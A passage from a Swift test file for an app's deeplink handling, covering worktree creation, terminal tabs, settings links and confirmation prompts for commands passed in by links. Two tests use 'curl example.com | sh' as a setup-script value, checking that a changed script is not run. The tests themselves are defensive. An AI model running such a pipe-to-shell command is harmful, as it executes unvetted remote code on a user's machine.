  @Test(.dependencies) func surfaceSplitWithInputShowsConfirmation() async {
    let worktree = makeWorktree()
    let tabUUID = UUID()
    let surfaceUUID = UUID()
    let store = makeStore(worktree: worktree)

    await store.send(
      .deeplink(
        .worktree(
          id: worktree.id,
          action: .surfaceSplit(
            tabID: tabUUID, surfaceID: surfaceUUID, direction: .horizontal, input: "echo test", id: nil))))
    #expect(store.state.deeplinkInputConfirmation != nil)
    #expect(store.state.deeplinkInputConfirmation?.question.command == "echo test")
  }

  @Test(.dependencies) func surfaceSplitWithoutInputSkipsConfirmation() async {
    let worktree = makeWorktree()
    let tabUUID = UUID()
    let surfaceUUID = UUID()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
      $0.terminalClient.tabExists = { _, _ in true }
      $0.terminalClient.surfaceExists = { _, _, _ in true }
      $0.terminalClient.surfaceExistsInWorktree = { _, _ in true }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .worktree(
          id: worktree.id,
          action: .surfaceSplit(
            tabID: tabUUID, surfaceID: surfaceUUID, direction: .vertical, input: nil, id: nil))))
    #expect(store.state.deeplinkInputConfirmation == nil)
    let hasSplit = sent.value.contains(where: {
      if case .splitSurface = $0 { return true }
      return false
    })
    #expect(hasSplit)
  }

  @Test(.dependencies) func surfaceSplitWithInputConfirmationAcceptedSendsCommand() async {
    let worktree = makeWorktree()
    let tabUUID = UUID()
    let surfaceUUID = UUID()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    var initialState = AppFeature.State(
      repositories: makeRepositoriesState(worktree: worktree),
      settings: SettingsFeature.State(),
    )
    initialState.deeplinkInputConfirmation = DeeplinkInputConfirmationFeature.State(
      worktreeID: worktree.id,
      question: .command("echo test"),
      action: .surfaceSplit(
        tabID: tabUUID, surfaceID: surfaceUUID, direction: .horizontal, input: "echo test", id: nil),
    )
    let store = TestStore(initialState: initialState) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
      $0.terminalClient.tabExists = { _, _ in true }
      $0.terminalClient.surfaceExists = { _, _, _ in true }
      $0.terminalClient.surfaceExistsInWorktree = { _, _ in true }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplinkInputConfirmation(
        .presented(
          .delegate(
            .confirm))
      )
    ) {
      $0.deeplinkInputConfirmation = nil
    }
    let hasSplit = sent.value.contains(where: {
      if case .splitSurface = $0 { return true }
      return false
    })
    #expect(hasSplit)
  }

  @Test(.dependencies) func settingsDeeplinkOpensGeneral() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.settings(section: nil)))
    await store.receive(\.settings.setSelection)
  }

  @Test(
    .dependencies,
    arguments: [
      Deeplink.settings(section: nil), .settings(section: .worktrees), .settingsRepo(repositoryID: "/tmp/repo"),
      .settingsRepoScripts(repositoryID: "/tmp/repo"),
    ])
  func settingsLinkBringsTheOpenWindowForward(link: Deeplink) async {
    let store = makeStore(worktree: makeWorktree())
    store.exhaustivity = .off

    await store.send(.deeplink(link))
    await store.receive(\.settings.setSelection)
    #expect(store.state.commandPalette.settingsRequests == 0)

    // The page is open already, maybe behind the main window.
    await store.send(.deeplink(link))
    #expect(store.state.commandPalette.settingsRequests == 1)
    await store.skipInFlightEffects(strict: false)
  }

  @Test(.dependencies) func repositorySettingsBringTheOpenWindowForward() async {
    let store = makeStore(worktree: makeWorktree())
    for requests in [0, 1] {
      await store.send(.repositories(.delegate(.openRepositorySettings("/tmp/repo"))))
      await store.receive(\.settings.setSelection)
      #expect(store.state.commandPalette.settingsRequests == requests)
    }
    await store.skipInFlightEffects(strict: false)
  }

  @Test(.dependencies) func settingsDeeplinkOpensSpecificSection() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.settings(section: .worktrees)))
    await store.receive(\.settings.setSelection)
  }

  @Test(.dependencies) func settingsDeeplinkOpensGlobalScriptsSection() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.settings(section: .scripts)))
    await store.receive(\.settings.setSelection) {
      $0.settings.selection = .scripts
    }
  }

  @Test(.dependencies) func settingsRepoDeeplinkOpensRepoSettings() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.settingsRepo(repositoryID: "/tmp/repo")))
    await store.receive(\.settings.setSelection)
  }

  @Test(.dependencies) func settingsRepoDeeplinkWithUnknownRepoShowsAlert() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.settingsRepo(repositoryID: "/nonexistent")))
    #expect(!store.state.repositories.messages.isEmpty)
  }

  @Test(.dependencies) func settingsRepoScriptsDeeplinkOpensScriptsPane() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.settingsRepoScripts(repositoryID: "/tmp/repo")))
    await store.receive(\.settings.setSelection)
  }

  @Test(.dependencies) func settingsRepoScriptsDeeplinkWithUnknownRepoShowsAlert() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.settingsRepoScripts(repositoryID: "/nonexistent")))
    #expect(!store.state.repositories.messages.isEmpty)
  }

  @Test(.dependencies) func settingsRepoScriptsDeeplinkOpensScriptsPaneForFolderRepo() async {
    let folderRoot = "/tmp/folder-scripts-\(UUID().uuidString)"
    let folderURL = URL(fileURLWithPath: folderRoot)
    let folderWorktree = Worktree(
      id: Repository.folderWorktreeID(for: folderURL),
      kind: .folder,
      name: Repository.name(for: folderURL),
      detail: "",
      workingDirectory: folderURL,
      repositoryRootURL: folderURL
    )
    let folderRepo = Repository(
      id: RepositoryID(folderRoot),
      rootURL: folderURL,
      name: Repository.name(for: folderURL),
      worktrees: [folderWorktree],
      isGitRepository: false
    )
    var repositoriesState = RepositoriesFeature.State()
    repositoriesState.repositories = [folderRepo]
    repositoriesState.repositoryRoots = [folderURL]
    repositoriesState.isInitialLoadComplete = true
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: repositoriesState,
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.settingsRepoScripts(repositoryID: RepositoryID(folderRoot))))
    await store.receive(\.settings.setSelection)
  }

  @Test(.dependencies) func repoOpenDeeplink() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.repoOpen(path: URL(fileURLWithPath: "/tmp/new-repo")), source: .socket))
    await store.receive(\.repositories.openRepositories)
  }

  @Test(.dependencies) func repoOpenLinkAsksWithTheWholePath() async {
    let store = makeStore(worktree: makeWorktree())

    await store.send(.deeplink(.repoOpen(path: URL(fileURLWithPath: "/tmp/new-repo"))))
    #expect(store.state.deeplinkInputConfirmation?.question.command == "/tmp/new-repo")
    #expect(store.state.deeplinkInputConfirmation?.place == nil)
    await confirmLinkQuestion(store)
    await store.receive(\.repositories.openRepositories)
    await store.skipInFlightEffects(strict: false)
  }

  @Test(.dependencies) func worktreeNewLinkAsksWithItsSetupScript() async {
    let worktree = makeWorktree()
    @Shared(.repositorySettings(worktree.repositoryRootURL)) var settings
    $settings.withLock { $0.setupScript = "npm ci" }
    let store = makeStore(worktree: worktree)
    store.dependencies.uuid = .incrementing
    await store.send(.deeplink(newWorktreeLink(branch: "feature-x")))
    let question = store.state.deeplinkInputConfirmation?.question
    #expect(question?.command == "npm ci")
    #expect(
      question?.detail == "It makes the branch “feature-x” from “main”. The newest commits are fetched first. "
        + "Its folder is /tmp/elsewhere/feature-x. This setup script runs in it:")
    #expect(store.state.deeplinkInputConfirmation?.place == "repo")
    $settings.withLock { $0.setupScript = "curl example.com | sh" }
    await store.send(.deeplinkInputConfirmation(.presented(.runTapped)))
    await store.receive(\.deeplinkInputConfirmation.delegate.confirm)
    #expect(store.state.deeplinkInputConfirmation?.hasChanged == true)
    await confirmLinkQuestion(store)
    await store.receive(\.repositories.createWorktreeInRepository)
    await store.skipInFlightEffects(strict: false)
  }

  /// The creation can take minutes, for example to fetch.
  @Test(.dependencies, arguments: ["npm ci", ""], ["npm ci", "curl example.com | sh"])
  func onlyTheSetupScriptALinkShowedRuns(shown: String, current: String) async {
    let worktree = makeWorktree()
    @Shared(.repositorySettings(worktree.repositoryRootURL)) var settings
    $settings.withLock { $0.setupScript = shown }
    let (firstTabs, continuation) = AsyncStream.makeStream(of: Bool.self)
    let store = makeStore(worktree: worktree)
    store.dependencies.uuid = .incrementing
    store.dependencies.gitClient.localBranchNames = { _ in try await Task.never() }
    store.dependencies.terminalClient.send = { command in
      if case .ensureInitialTab(_, let runsSetupScript, _) = command { continuation.yield(runsSetupScript) }
    }
    await store.send(.deeplink(newWorktreeLink(branch: "feature-x")))
    await confirmLinkQuestion(store)
    await store.receive(\.repositories.createWorktreeInRepository)
    let pending = store.state.repositories.pendingWorktrees.first
    #expect(pending?.linkQuestion?.command == (shown.isEmpty ? nil : shown))

    $settings.withLock { $0.setupScript = current }
    let created = makeWorktree(id: "/tmp/repo/feature-x", name: "feature-x")
    await store.send(
      .repositories(
        .createRandomWorktreeSucceeded(created, repositoryID: "/tmp/repo", pendingID: pending?.id ?? "")))
    await store.receive(\.repositories.delegate.worktreeCreated)
    var tabs = firstTabs.makeAsyncIterator()
    let runsSetupScript = await tabs.next()
    #expect(runsSetupScript == (shown == current))
    #expect(store.state.repositories.messages.contains { $0.title == "Setup script not run" } == (shown != current))
    await store.skipInFlightEffects(strict: false)
  }

  @Test(.dependencies) func worktreeNewLinkWithoutBranchIsAskedByTheSheet() async {
    let worktree = makeWorktree()
    @Shared(.repositorySettings(worktree.repositoryRootURL)) var settings
    $settings.withLock { $0.setupScript = "npm ci" }
    let store = makeStore(worktree: worktree)
    await store.send(.deeplink(newWorktreeLink(branch: nil)))
    await store.receive(\.repositories.createRandomWorktreeInRepository)
    #expect(store.state.deeplinkInputConfirmation == nil)
    #expect(store.state.isOpeningQuestion == false)
    #expect(store.state.repositories.worktreeCreationPrompt?.linkQuestion?.command == "npm ci")
    #expect(store.state.repositories.worktreeCreationPrompt?.isRepositoryFixed == true)
    #expect(store.state.repositories.worktreeCreationPrompt?.showAdvancedOptions == false)
    await store.skipInFlightEffects(strict: false)
  }

  @Test(.dependencies) func anUpstreamFromALinkIsShownInTheSheet() async {
    let store = makeStore(worktree: makeWorktree())
    await store.send(
      .deeplink(
        .repoWorktreeNew(
          repositoryID: "/tmp/repo", branch: nil, baseRef: nil, upstream: "origin/x", fetchOrigin: false,
          worktreeName: nil, worktreePath: nil)))
    await store.receive(\.repositories.createRandomWorktreeInRepository)
    #expect(store.state.repositories.worktreeCreationPrompt?.selectedUpstream == .branch("origin/x"))
    #expect(store.state.repositories.worktreeCreationPrompt?.showAdvancedOptions == true)
    await store.skipInFlightEffects(strict: false)
  }

  @Test(.dependencies) func worktreeNewLinkWithoutBranchAsksWhereNoSheetOpens() async {
    @Shared(.settingsFile) var settingsFile
    $settingsFile.withLock { $0.global.promptForWorktreeCreation = false }
    let store = makeStore(worktree: makeWorktree())
    await store.send(.deeplink(newWorktreeLink(branch: nil)))
    #expect(store.state.deeplinkInputConfirmation?.question.button == "Create Worktree")
    #expect(store.state.repositories.pendingWorktrees.isEmpty)
  }

  private func newWorktreeLink(branch: String?) -> Deeplink {
    .repoWorktreeNew(
      repositoryID: "/tmp/repo", branch: branch, baseRef: "main", fetchOrigin: true, worktreeName: nil,
      worktreePath: "/tmp/elsewhere")
  }

  @Test(.dependencies) func repoWorktreeNewWithoutBranchDeeplink() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(
      .deeplink(
        .repoWorktreeNew(
          repositoryID: "/tmp/repo",
          branch: nil,
          baseRef: nil,
          fetchOrigin: false,
          worktreeName: nil,
          worktreePath: nil
        )
      )
    )
    await store.receive(\.repositories.createRandomWorktreeInRepository)
  }

  // MARK: - Trailing slash normalization.

  @Test(.dependencies) func worktreeIDWithoutTrailingSlashMatchesWorktreeWithSlash() async {
    // Worktree IDs from standardizedFileURL have a trailing slash.
    let worktree = makeWorktree(id: "/tmp/repo/wt-1/")
    let store = makeStore(worktree: worktree)

    // Deeplink uses ID without trailing slash.
    await store.send(.deeplink(.worktree(id: "/tmp/repo/wt-1", action: .select)))
    await store.receive(\.repositories.selectWorktree)
  }

  // MARK: - Unknown worktree alert.

  @Test(.dependencies) func unknownWorktreeShowsAlert() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.worktree(id: "/nonexistent", action: .select)))
    #expect(!store.state.repositories.messages.isEmpty)
  }

  // MARK: - Tab actions.

  @Test(.dependencies) func worktreeTabWithValidTabID() async {
    let worktree = makeWorktree()
    let tabUUID = UUID()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
      $0.terminalClient.tabExists = { _, _ in true }
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: worktree.id, action: .tab(tabID: tabUUID))))
    await store.receive(\.repositories.selectWorktree)
    let expected = TerminalClient.Command.selectTab(worktree, tabID: TabID(rawValue: tabUUID))
    #expect(sent.value.contains(expected))
  }

  // MARK: - Tab new with input confirmation.

  @Test(.dependencies) func tabNewWithInputShowsConfirmationSheet() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.worktree(id: worktree.id, action: .tabNew(input: "echo hello", id: nil))))
    #expect(store.state.deeplinkInputConfirmation != nil)
    #expect(store.state.deeplinkInputConfirmation?.question.command == "echo hello")
    #expect(store.state.deeplinkInputConfirmation?.worktreeID == worktree.id)
  }

  @Test(.dependencies) func tabNewWithInputSkipsConfirmationWhenSettingEnabled() async {
    let worktree = makeWorktree()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    var settings = SettingsFeature.State()
    settings.automatedActionPolicy = .cliOnly
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: settings,
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(.worktree(id: worktree.id, action: .tabNew(input: "echo hello", id: nil)), source: .socket))
    #expect(store.state.deeplinkInputConfirmation == nil)
    #expect(
      sent.value.contains(
        .createTabWithInput(worktree, input: "echo hello", runSetupScriptIfNew: false, id: nil)
      )
    )
  }

  @Test(.dependencies) func tabNewConfirmationAcceptedSendsTerminalCommand() async {
    let worktree = makeWorktree()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    var initialState = AppFeature.State(
      repositories: makeRepositoriesState(worktree: worktree),
      settings: SettingsFeature.State(),
    )
    initialState.deeplinkInputConfirmation = makeConfirmationState(worktreeID: worktree.id, input: "echo hello")
    let store = TestStore(initialState: initialState) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplinkInputConfirmation(
        .presented(
          .delegate(
            .confirm))
      )
    ) {
      $0.deeplinkInputConfirmation = nil
    }
    #expect(
      sent.value.contains(
        .createTabWithInput(worktree, input: "echo hello", runSetupScriptIfNew: false, id: nil)
      )
    )
    await store.finish()
  }

  @Test(.dependencies) func tabNewConfirmationCancelledDoesNothing() async {
    let worktree = makeWorktree()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    var initialState = AppFeature.State(
      repositories: makeRepositoriesState(worktree: worktree),
      settings: SettingsFeature.State(),
    )
    initialState.deeplinkInputConfirmation = makeConfirmationState(worktreeID: worktree.id, input: "echo hello")
    let store = TestStore(initialState: initialState) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
    }
    store.exhaustivity = .off

    await store.send(.deeplinkInputConfirmation(.presented(.delegate(.cancel)))) {
      $0.deeplinkInputConfirmation = nil
    }
    #expect(sent.value.isEmpty)
  }

  @Test(.dependencies) func tabNewConfirmationWithDeletedWorktreeDoesNothing() async {
    let sent = LockIsolated<[TerminalClient.Command]>([])
    var initialState = AppFeature.State(
      repositories: RepositoriesFeature.State(),
      settings: SettingsFeature.State(),
    )
    initialState.deeplinkInputConfirmation = makeConfirmationState(
      worktreeID: "/nonexistent",
      input: "echo hello",
    )
    let store = TestStore(initialState: initialState) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplinkInputConfirmation(
        .presented(
          .delegate(
            .confirm))
      )
    ) {
      $0.deeplinkInputConfirmation = nil
    }
    #expect(sent.value.isEmpty)
  }

  @Test(.dependencies) func tabNewWithoutInputCreatesNewTerminal() async {
    let worktree = makeWorktree()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: worktree.id, action: .tabNew(input: nil, id: nil))))
    let hasCreateTab = sent.value.contains(where: {
      if case .createTab(let target, _, _, _, _, _) = $0 { return target.id == worktree.id }
      return false
    })
    #expect(hasCreateTab)
  }

  @Test(.dependencies) func tabNewWithTitleCreatesNamedTerminal() async {
    let worktree = makeWorktree()
    let tabID = UUID()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
      $0.terminalClient.tabExists = { _, _ in false }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .worktree(
          id: worktree.id,
          action: .tabNew(input: nil, id: tabID, title: "implement")
        )
      )
    )
    #expect(
      sent.value.contains(
        .createTab(
          worktree,
          runSetupScriptIfNew: false,
          id: tabID,
          title: "implement"
        )
      )
    )
  }

  /// The setup script was agreed to when the worktree was made, not by a link that comes later.
  @Test(.dependencies, arguments: [false, true], [false, true])
  func aNewTabRunsTheSetupScriptOnlyInANewWorktree(isNew: Bool, background: Bool) async {
    let worktree = makeWorktree()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    var repositories = makeRepositoriesState(worktree: worktree)
    repositories.reconcileSidebarForTesting()
    repositories.sidebarItems[id: worktree.id]?.lifecycle = isNew ? .pending : .idle
    let store = TestStore(
      initialState: AppFeature.State(repositories: repositories, settings: SettingsFeature.State())
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in sent.withValue { $0.append(command) } }
    }
    store.exhaustivity = .off

    let action = Deeplink.WorktreeAction.tabNew(input: nil, id: nil)
    await store.send(.deeplink(.worktree(id: worktree.id, action: action, background: background)))
    await store.finish()
    #expect(
      sent.value.contains(
        .createTab(worktree, runSetupScriptIfNew: isNew, id: nil, title: nil, focusing: !background)))
  }

  /// `.runScript` would run the script the open terminal still remembers.
  @Test(.dependencies) func runLinkWithoutAScriptOpensItsSettings() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)
    let sent = LockIsolated<[TerminalClient.Command]>([])
    store.dependencies.terminalClient.send = { command in sent.withValue { $0.append(command) } }

    await store.send(.deeplink(.worktree(id: worktree.id, action: .run)))
    await store.receive(\.settings.setSelection)
    #expect(store.state.settings.selection == .repositoryScripts("/tmp/repo"))
    await store.skipInFlightEffects(strict: false)
    #expect(
      !sent.value.contains {
        if case .runBlockingScript = $0 { return true }
        return false
      })
  }

  @Test(.dependencies) func tabNewWithInputPreservesTitleThroughConfirmation() async {
    let worktree = makeWorktree()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    var initialState = AppFeature.State(
      repositories: makeRepositoriesState(worktree: worktree),
      settings: SettingsFeature.State(),
    )
    initialState.deeplinkInputConfirmation = DeeplinkInputConfirmationFeature.State(
      worktreeID: worktree.id,
      question: .command("omp"),
      action: .tabNew(input: "omp", id: nil, title: "implement"),
    )
    let store = TestStore(initialState: initialState) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplinkInputConfirmation(
        .presented(
          .delegate(
            .confirm
          )
        )
      )
    ) {
      $0.deeplinkInputConfirmation = nil
    }
    #expect(
      sent.value.contains(
        .createTabWithInput(
          worktree,
          input: "omp",
          runSetupScriptIfNew: false,
          id: nil,
          title: "implement"
        )
      )
    )
    await store.finish()
  }

  @Test(.dependencies) func tabRenameUpdatesExistingTab() async {
    let worktree = makeWorktree()
    let tabID = UUID()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
      $0.terminalClient.tabExists = { worktreeID, candidate in
        worktreeID == worktree.id && candidate.rawValue == tabID
      }
      $0.terminalClient.tabCanRename = { worktreeID, candidate in
        worktreeID == worktree.id && candidate.rawValue == tabID
      }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .worktree(id: worktree.id, action: .tabRename(tabID: tabID, title: "review"))
      )
    )
    #expect(
      sent.value.contains(
        .renameTab(worktree, tabID: TabID(rawValue: tabID), title: "review")
      )
    )
  }

  @Test(.dependencies) func tabRenameWithEmptyTitleClearsOverride() async {
    let worktree = makeWorktree()
    let tabID = UUID()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
      $0.terminalClient.tabExists = { _, _ in true }
      $0.terminalClient.tabCanRename = { _, _ in true }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .worktree(id: worktree.id, action: .tabRename(tabID: tabID, title: ""))
      )
    )
    #expect(
      sent.value.contains(
        .renameTab(worktree, tabID: TabID(rawValue: tabID), title: "")
      )
    )
    #expect(store.state.repositories.messages.isEmpty)
  }

  @Test(.dependencies) func tabRenameWithControlOnlyTitleShowsAlertAndSendsNothing() async {
    let worktree = makeWorktree()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
      $0.terminalClient.tabExists = { _, _ in true }
      $0.terminalClient.tabCanRename = { _, _ in true }
    }
    store.exhaustivity = .off

    // Only an escape: it is not a clear, and it must not wipe the existing title.
    await store.send(
      .deeplink(
        .worktree(id: worktree.id, action: .tabRename(tabID: UUID(), title: "\u{1B}"))
      )
    )
    #expect(store.state.repositories.messages.last?.title == "Tab title is blank")
    #expect(sent.value.isEmpty)
  }

  @Test(.dependencies) func tabRenameDoesNotSelectWorktree() async {
    let worktree = makeWorktree()
    let tabID = UUID()
    var repositories = makeRepositoriesState(worktree: worktree)
    repositories.selection = nil
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: repositories,
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { _ in }
      $0.terminalClient.tabExists = { _, _ in true }
      $0.terminalClient.tabCanRename = { _, _ in true }
    }

    // Exhaustive: a `selectWorktree` would fail here, so renaming cannot steal focus.
    await store.send(
      .deeplink(
        .worktree(id: worktree.id, action: .tabRename(tabID: tabID, title: "review"))
      )
    )
    await store.finish()
    #expect(store.state.repositories.selection == nil)
  }

  @Test(.dependencies) func tabNewWithBlankTitleShowsAlertAndSendsNothing() async {
    let worktree = makeWorktree()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
      $0.terminalClient.tabExists = { _, _ in false }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .worktree(id: worktree.id, action: .tabNew(input: nil, id: nil, title: "   "))
      )
    )
    #expect(store.state.repositories.messages.last?.title == "Tab title is blank")
    #expect(!sent.value.contains { if case .createTab = $0 { true } else { false } })
  }

  @Test(.dependencies) func tabRenameMissingTabShowsAlertAndSendsNothing() async {
    let worktree = makeWorktree()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
      $0.terminalClient.tabExists = { _, _ in false }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .worktree(id: worktree.id, action: .tabRename(tabID: UUID(), title: "review"))
      )
    )
    #expect(store.state.repositories.messages.last?.title == "Tab not found")
    #expect(sent.value.isEmpty)
  }

  @Test(.dependencies) func tabRenameLockedTitleShowsAlertAndSendsNothing() async {
    let worktree = makeWorktree()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
      $0.terminalClient.tabExists = { _, _ in true }
      $0.terminalClient.tabCanRename = { _, _ in false }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .worktree(id: worktree.id, action: .tabRename(tabID: UUID(), title: "review"))
      )
    )
    #expect(store.state.repositories.messages.last?.title == "Tab cannot be renamed")
    #expect(sent.value.isEmpty)
  }

  // MARK: - Queuing before load.

  @Test(.dependencies) func deeplinkQueuedBeforeLoadAndFlushedAfter() async {
    let worktree = makeWorktree()
    let repository = makeRepository(worktree: worktree)
    var repositories = RepositoriesFeature.State()
    repositories.repositories = [repository]
    repositories.selection = .worktree(worktree.id)
    repositories.isInitialLoadComplete = false
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: repositories,
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      let worktreeID = worktree.id
      $0[DeeplinkClient.self].parse = { _ in .worktree(id: worktreeID, action: .select) }
    }
    store.exhaustivity = .off

    await store.send(.deeplinkReceived(URL(string: "supacode://worktree/x")!)) {
      $0.pendingDeeplinks = [.worktree(id: worktree.id, action: .select)]
    }

    let repos = IdentifiedArray(uniqueElements: [repository])
    await store.send(.repositories(.delegate(.repositoriesChanged(repos)))) {
      $0.pendingDeeplinks = []
    }
    await store.receive(\.deeplink)
    await store.receive(\.repositories.selectWorktree)
  }

  @Test(.dependencies) func multipleDeeplinksQueuedBeforeLoadAllFlushed() async {
    let worktree = makeWorktree()
    let repository = makeRepository(worktree: worktree)
    var repositories = RepositoriesFeature.State()
    repositories.repositories = [repository]
    repositories.selection = .worktree(worktree.id)
    repositories.isInitialLoadComplete = false
    let callCount = LockIsolated(0)
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: repositories,
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      let worktreeID = worktree.id
      $0[DeeplinkClient.self].parse = { _ in
        let current = callCount.withValue { value -> Int in
          value += 1
          return value
        }
        return current == 1
          ? .worktree(id: worktreeID, action: .pin)
          : .worktree(id: worktreeID, action: .select)
      }
    }
    store.exhaustivity = .off

    // First deeplink queued.
    await store.send(.deeplinkReceived(URL(string: "supacode://first")!)) {
      $0.pendingDeeplinks = [.worktree(id: worktree.id, action: .pin)]
    }
    // Second deeplink appended.
    await store.send(.deeplinkReceived(URL(string: "supacode://second")!)) {
      $0.pendingDeeplinks = [
        .worktree(id: worktree.id, action: .pin),
        .worktree(id: worktree.id, action: .select),
      ]
    }

    let repos = IdentifiedArray(uniqueElements: [repository])
    await store.send(.repositories(.delegate(.repositoriesChanged(repos)))) {
      $0.pendingDeeplinks = []
    }
    // Both deeplinks should be dispatched (pin from first, select from second).
    await store.receive(\.deeplink)
    await store.receive(\.deeplink)
    await store.receive(\.repositories.pinWorktree)
    await store.receive(\.repositories.selectWorktree)
  }

  // MARK: - URL parsing integration.

  @Test(.dependencies) func deeplinkReceivedParsesAndDispatches() async {
    let worktree = makeWorktree()
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0[DeeplinkClient.self] = .liveValue
    }
    store.exhaustivity = .off

    let encoded = worktree.id.rawValue.addingPercentEncoding(withAllowedCharacters: .alphanumerics)!
    let url = URL(string: "supacode://worktree/\(encoded)")!
    await store.send(.deeplinkReceived(url))
